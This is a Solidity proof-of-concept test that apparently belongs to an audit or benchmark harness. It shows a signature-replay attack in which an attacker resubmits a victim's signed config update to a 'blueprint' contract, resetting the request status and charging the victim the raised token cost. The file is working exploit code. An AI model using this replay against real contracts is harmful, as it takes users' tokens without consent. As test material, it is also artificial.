// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L13_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    address private constant BOB = address(0xB0B);

    function _sign(uint256 pk, bytes32 pid, string memory cfg) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10);
    }

    function _createAgent(address alice, bytes32 pid) internal returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _firstUpdate(address alice, bytes32 pid, bytes32 requestID, string memory cfg) internal {
        bytes memory sig = _sign(ALICE_PK, pid, cfg);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );
    }

    function _statusOf(bytes32 requestID) internal view returns (uint256 status) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (status, ) = abi.decode(data, (uint256, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        address alice = vm.addr(ALICE_PK);
        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 pid = keccak256("project-replay");
        bytes32 requestID = _createAgent(alice, pid);

        string memory cfg = "config-v1";
        _firstUpdate(alice, pid, requestID, cfg);

        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, requestID, "proof1");

        uint256 balBefore = mockToken.balanceOf(alice);

        bytes memory sig = _sign(ALICE_PK, pid, cfg);
        vm.prank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );

        assertEq(_statusOf(requestID), 2, "status not reset to Pickup");
        assertEq(balBefore - mockToken.balanceOf(alice), 100, "replay not charged current cost");
    }
}
